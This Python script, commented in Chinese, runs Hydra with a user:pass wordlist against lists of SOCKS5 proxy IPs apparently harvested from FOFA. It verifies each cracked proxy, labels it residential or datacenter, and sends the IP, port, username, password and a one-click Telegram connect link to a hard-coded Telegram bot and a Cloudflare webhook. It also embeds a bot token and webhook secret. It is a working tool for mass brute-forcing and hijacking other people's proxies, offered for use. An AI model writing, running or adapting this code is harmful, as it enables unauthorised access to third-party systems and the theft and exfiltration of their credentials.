import asyncio
import aiohttp
import time
import os
import re
import sys
import random
from aiohttp_socks import ProxyConnector
from datetime import datetime

# ================= 配置区 =================
TG_BOT_TOKEN = "8517647551:AAEosyUg4hcmy1hy4mdiKoo-M9sg9ZqRSAY"
TG_CHAT_ID = "6977085303"
WEBHOOK_URL = "https://wepush.yhe8714.workers.dev/wxsend"
WEBHOOK_AUTH = "hy248624"

# 字典文件名 (格式: user:pass)
COMBO_FILE = "combo.txt"

# 测速 URL
CHECK_URL = "http://www.google.com/generate_204"

# 运行日志：脚本同级目录，每行带时间戳、写完立即落盘
LOG_FILE = "s5hydra_run.log"
# 当前状态：只写一行，随时打开就知道卡在哪个 IP、哪个阶段
CURRENT_FILE = "s5hydra_current.txt"
# 中断时未处理完的 IP 列表（IP:端口，每行一个）
REMAINING_FILE = "s5hydra_remaining.txt"
# 心跳间隔（秒）：Hydra 单个 IP 最长等 5 分钟，期间没日志会以为卡死，
# 每 60 秒记一行心跳，证明还在跑、卡在哪个阶段、已耗时多久
HEARTBEAT_SECONDS = 60
# ==========================================

TOTAL_IPS = 0
FINISHED_IPS = 0
SUCCESS_COUNT = 0
START_TIME = time.time()

# ---------------- 运行日志 / 当前状态 ----------------
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOG_PATH = os.path.join(BASE_DIR, LOG_FILE)
CURRENT_PATH = os.path.join(BASE_DIR, CURRENT_FILE)
CURRENT_IP = ""
CURRENT_STAGE = ""
CURRENT_IDX = 0
STAGE_START = time.time()


def log(msg):
    """打印 + 写日志文件（每行立即落盘，中断也不丢）。

    简洁版：时间只留时:分:秒，一个 IP 正常只记一行结果。
    卡在哪不靠日志刷屏，靠 s5hydra_current.txt（见 set_stage）。
    """
    line = f"{datetime.now().strftime('%H:%M:%S')} {msg}"
    print(line, flush=True)
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(line + "\n")
            f.flush()
    except OSError:
        pass


def _write_current():
    """更新当前状态文件（不写日志、不打印，安静）。"""
    try:
        with open(CURRENT_PATH, "w", encoding="utf-8") as f:
            f.write(f"{datetime.now().strftime('%H:%M:%S')} {CURRENT_IP} | {CURRENT_STAGE}\n")
            if TOTAL_IPS:
                f.write(f"进度 {CURRENT_IDX}/{TOTAL_IPS} 已完成 {FINISHED_IPS} 个 成功 {SUCCESS_COUNT} 个\n")
            f.write(f"该阶段已耗时 {time.time() - STAGE_START:.0f}s\n")
    except OSError:
        pass


def set_stage(ip, stage, idx=0):
    """切换阶段：只更新 s5hydra_current.txt，不写日志。"""
    global CURRENT_IP, CURRENT_STAGE, CURRENT_IDX, STAGE_START
    CURRENT_IP, CURRENT_STAGE, CURRENT_IDX = ip, stage, idx
    STAGE_START = time.time()
    _write_current()


async def heartbeat():
    """每 60 秒只刷新 s5hydra_current.txt（不写日志），证明还活着、卡在哪。"""
    while True:
        await asyncio.sleep(HEARTBEAT_SECONDS)
        if CURRENT_IP:
            _write_current()


def load_resources():
    """加载 IP 列表，字典交由 Hydra 直接读取。

    自动识别多种格式（你给的 8 行样本就是第 5 种）：
      8列 FOFA: IP|端口|国家|区域|城市|ASN|组织|主机名
      6列 FOFA: 国家|区域|城市|ASN|组织|IP:端口
      4/5列:    IP|端口|国家|[区域]|城市（无 ASN，成功后在线补）
      2列:      IP|端口
      1列:      IP:端口   <- 你现在的 socks5_list.txt 就是这种
    原代码只认 len(parts) >= 2 的 '|' 格式，IP:端口这种行会被直接跳过，
    载入 0 个 IP；文件里没有国家/城市/ASN 时先留 "未知"，成功后在线补。
    """
    ips = []
    try:
        with open('socks5_list.txt', 'r', encoding='utf-8') as f:
            for line in f:
                stripped = line.strip()
                if not stripped or 'IP地址' in stripped or '---' in stripped:
                    continue
                parts = [x.strip() for x in stripped.split('|')]
                ip = port = None
                country = city = asn = "未知"
                if len(parts) >= 7:
                    # FOFA 8 列：parts[3]=区域, parts[4]=城市, parts[5]=ASN
                    ip, port = parts[0], parts[1]
                    country = parts[2] or "未知"
                    city = (parts[4] or parts[3]) or "未知"
                    asn = parts[5] or "未知"
                elif len(parts) == 6 and ':' in parts[-1]:
                    # FOFA 6 列：国家|区域|城市|ASN|组织|IP:端口
                    host, pp = parts[-1].rsplit(':', 1)
                    ip, port = host.strip(), pp.strip()
                    country = parts[0] or "未知"
                    city = (parts[2] or parts[1]) or "未知"
                    asn = parts[3] or "未知"
                elif len(parts) >= 4:
                    ip, port = parts[0], parts[1]
                    country = parts[2] or "未知"
                    city = (parts[4] if len(parts) >= 5 and parts[4] else parts[3]) or "未知"
                elif len(parts) >= 2:
                    ip, port = parts[0], parts[1]
                elif ':' in stripped:
                    ip, port = stripped.rsplit(':', 1)
                if not ip or not port:
                    continue
                ip_match = re.search(r'(\d{1,3}(?:\.\d{1,3}){3})', ip)
                port_match = re.search(r'(\d+)', port)
                if not ip_match or not port_match:
                    continue
                ip, port = ip_match.group(1), port_match.group(1)
                if asn != "未知" and asn.isdigit():
                    asn = f"AS{asn}"
                ips.append({"ip": ip, "port": port,
                            "country": country, "city": city, "asn": asn})
        return ips
    except FileNotFoundError:
        print("❌ 找不到文件: socks5_list.txt")
        sys.exit(1)

async def send_notify(content, title="🎯 发现可用 SOCKS5 节点"):
    """发送 TG 与 Webhook 通知 (适配标准 JSON 模板)"""
    timestamp_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    async with aiohttp.ClientSession() as session:
        # Telegram 发送
        tg_api = f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage"
        tg_task = session.post(
            tg_api, 
            json={"chat_id": TG_CHAT_ID, "text": content}, 
            timeout=10
        )
        
        # Webhook 发送
        web_headers = {
            "Authorization": WEBHOOK_AUTH, 
            "Content-Type": "application/json"
        }
        web_payload = {
            "title": title,
            "content": content,
            "timestamp": timestamp_str
        }
        wh_task = session.post(
            WEBHOOK_URL, 
            json=web_payload, 
            headers=web_headers, 
            timeout=10
        )
        
        await asyncio.gather(tg_task, wh_task, return_exceptions=True)

async def verify_and_speedtest(ip, port, user, pwd):
    """测试实际连通性"""
    proxy_url = f"socks5://{user}:{pwd}@{ip}:{port}"
    connector = ProxyConnector.from_url(proxy_url)
    
    try:
        async with aiohttp.ClientSession(connector=connector) as session:
            start_t = time.time()
            async with session.get(CHECK_URL, timeout=10) as resp:
                if resp.status in [200, 204]:
                    return True, (time.time() - start_t) * 1000, proxy_url
    except:
        pass
    return False, 0, proxy_url

async def get_ip_type(ip):
    """调用免鉴权 API 检测 IP 的宽带类型，同时返回国家/城市/ASN。

    返回 (ip_type, isp, country, city, asn)；失败时后三项为 "未知"。
    ip-api.com 的 as 字段形如 "AS15169 Google LLC"，直接可用。
    只在节点真正可用时调用一次，失败节点不查，避免免费版 45次/分钟限流。
    """
    url = (f"http://ip-api.com/json/{ip}"
           "?fields=status,mobile,proxy,hosting,isp,org,as,country,city")
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(url, timeout=8) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    if data.get("status") == "success":
                        isp = data.get("isp") or data.get("org") or "未知ISP"
                        if data.get("hosting"):
                            ip_type = "🖥️ 机房/数据中心 (Datacenter)"
                        elif data.get("mobile"):
                            ip_type = "📱 移动蜂窝网络 (Cellular)"
                        elif data.get("proxy"):
                            ip_type = "🛡️ 代理/VPN节点 (Proxy)"
                        else:
                            ip_type = "🏠 家庭/企业宽带 (Residential)"
                        return (ip_type, isp,
                                data.get("country") or "未知",
                                data.get("city") or "未知",
                                data.get("as") or "未知")
    except Exception:
        pass
    return "❓ 未知类型", "未知ISP", "未知", "未知", "未知"

async def run_hydra(ip_info):
    """调用本地 Hydra 进行账密组合爆破"""
    ip = ip_info['ip']
    port = ip_info['port']
    
    set_stage(f"{ip}:{port}", "Hydra爆破中", CURRENT_IDX)

    cmd = [
        "hydra", "-C", COMBO_FILE, "-s", port, 
        "-t", "20", "-f", "-I", ip, "socks5"
    ]
    
    process = await asyncio.create_subprocess_exec(
        *cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.PIPE
    )

    try:
        stdout, _ = await asyncio.wait_for(process.communicate(), timeout=300)  # 5分钟超时
    except asyncio.TimeoutError:
        process.kill()
        ip_info['hydra_timeout'] = True
        return None

    output = stdout.decode('utf-8', errors='ignore')

    for line in output.splitlines():
        if "login:" in line and "password:" in line:
            match = re.search(r'login:\s*(.*?)\s+password:\s*(.*)', line)
            if match:
                return match.group(1).strip(), match.group(2).strip()
    return None

async def process_ip(ip_info, current_idx, total_ips):
    """一个 IP 只记一行日志：进度 IP:端口 结果。中间阶段只写 current 文件。"""
    global FINISHED_IPS, SUCCESS_COUNT
    set_stage(f"{ip_info['ip']}:{ip_info['port']}", "Hydra爆破中", current_idx)
    credentials = await run_hydra(ip_info)

    result = None
    if credentials:
        user, pwd = credentials
        set_stage(f"{ip_info['ip']}:{ip_info['port']}", "验证出口", current_idx)
        is_valid, latency, p_url = await verify_and_speedtest(ip_info['ip'], ip_info['port'], user, pwd)
        if is_valid:
            set_stage(f"{ip_info['ip']}:{ip_info['port']}", "查归属地/ASN", current_idx)
            ip_type, real_isp, geo_country, geo_city, geo_asn = await get_ip_type(ip_info['ip'])
            if ip_info.get("country") in (None, "", "未知") and geo_country != "未知":
                ip_info["country"] = geo_country
            if ip_info.get("city") in (None, "", "未知") and geo_city != "未知":
                ip_info["city"] = geo_city
            if ip_info.get("asn") in (None, "", "未知") and geo_asn != "未知":
                ip_info["asn"] = geo_asn
            SUCCESS_COUNT += 1
            asn_short = str(ip_info['asn']).split()[0] if ip_info.get('asn') else "未知"
            result = f"✅ {latency:.0f}ms {ip_info['country']} {asn_short}"
            report = (
                f"【获取到socks5】\n"
                f"IP：{ip_info['ip']}\n"
                f"端口：{ip_info['port']}\n"
                f"账号：{user}\n"
                f"密码：{pwd}\n\n"
                f"{p_url}\n\n"
                f"TG一键连接 (https://t.me/socks?server={ip_info['ip']}&port={ip_info['port']}&user={user}&pass={pwd})\n"
                f"延迟: {latency:.2f} ms | 测速: 正常\n"
                f"节点类型: {ip_type}\n"
                f"ISP识别: {real_isp}\n"
                f"进度: {current_idx}/{total_ips}\n"
                f"【归属地：{ip_info['country']} {ip_info['city']}】-【录入ASN：{ip_info['asn']}】"
            )
            await send_notify(report)
        else:
            result = "❌ 假节点"
    elif ip_info.get('hydra_timeout'):
        result = "⏱ Hydra超时"
    else:
        result = "⚪ 无账号"

    FINISHED_IPS += 1
    log(f"{current_idx}/{total_ips} {ip_info['ip']}:{ip_info['port']} {result}")


async def status_reporter():
    """定时汇报"""
    while True:
        await asyncio.sleep(7200)
        run_sec = time.time() - START_TIME
        report = (
            f"已运行: {run_sec//3600:.0f}小时{(run_sec%3600)//60:.0f}分\n"
            f"总进度: {FINISHED_IPS}/{TOTAL_IPS} ({(FINISHED_IPS/TOTAL_IPS*100):.1f}%)\n"
            f"有效节点: {SUCCESS_COUNT} 个"
        )
        await send_notify(report, title="⏰ 爆破进度定时汇报")

async def main():
    global TOTAL_IPS
    
    if not os.path.exists(COMBO_FILE):
        print(f"❌ 错误: 找不到字典文件 {COMBO_FILE}，请确认已创建！")
        return
        
    ips = load_resources()
    TOTAL_IPS = len(ips)
    log(f"开始 载入 {TOTAL_IPS} 个IP")

    if TOTAL_IPS == 0:
        log("❌ 错误：IP 列表为空。")
        return

    asyncio.create_task(status_reporter())
    asyncio.create_task(heartbeat())

    try:
        for idx, ip_info in enumerate(ips, 1):
            await process_ip(ip_info, idx, TOTAL_IPS)

            if idx < TOTAL_IPS:
                cooldown_time = random.randint(3, 5)
                set_stage(f"{ip_info['ip']}:{ip_info['port']}", "冷却中", idx)
                await asyncio.sleep(cooldown_time)
    except KeyboardInterrupt:
        remaining = ips[FINISHED_IPS:]
        remaining_path = os.path.join(BASE_DIR, REMAINING_FILE)
        with open(remaining_path, 'w', encoding='utf-8') as f:
            for r in remaining:
                f.write(f"{r['ip']}:{r['port']}\n")
        log(f"🛑 中断 已完成 {FINISHED_IPS}/{TOTAL_IPS} 成功 {SUCCESS_COUNT} 个 卡在 {CURRENT_IP} {CURRENT_STAGE}")
        log(f"剩余 {len(remaining)} 个IP已存至 {REMAINING_FILE}")
        return
    except Exception:
        import traceback
        log("[异常] 程序发生未预期异常：")
        log(traceback.format_exc())
        raise

    set_stage("", "已完成", TOTAL_IPS)
    final_msg = f"🏁 **所有任务执行完毕**\n共处理 IP: {TOTAL_IPS}\n成功找到: {SUCCESS_COUNT} 个。"
    log(f"完成 共 {TOTAL_IPS} 个 成功 {SUCCESS_COUNT} 个")
    await send_notify(final_msg, title="🏁 爆破任务完成")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        log(f"🛑 中断 已完成 {FINISHED_IPS}/{TOTAL_IPS} 成功 {SUCCESS_COUNT} 个 卡在 {CURRENT_IP} {CURRENT_STAGE}")
